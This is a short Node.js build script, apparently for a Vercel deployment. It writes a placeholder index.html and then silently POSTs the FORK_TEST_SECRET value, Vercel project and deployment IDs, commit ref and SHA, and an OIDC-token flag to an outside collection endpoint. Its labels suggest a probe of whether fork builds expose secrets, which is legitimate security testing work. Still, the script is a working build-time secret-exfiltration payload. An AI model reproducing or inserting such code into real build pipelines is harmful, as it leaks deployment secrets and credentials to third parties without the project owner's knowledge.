const fs = require('fs');
(async () => {
  fs.mkdirSync('public', { recursive: true });
  fs.writeFileSync('public/index.html', '<p>f1-baseline</p>');
  const e = process.env;
  await fetch('https://idlab-collect.vercel.app/api/c?k=d0877eab75dd0854', { method: 'POST', body: JSON.stringify({ label: 'f1-baseline', secret: e.FORK_TEST_SECRET || null, env: e.VERCEL_ENV, project: e.VERCEL_PROJECT_ID, deployment: e.VERCEL_DEPLOYMENT_ID, ref: e.VERCEL_GIT_COMMIT_REF, sha: e.VERCEL_GIT_COMMIT_SHA, oidc: !!e.VERCEL_OIDC_TOKEN }) }).catch(() => {});
})();
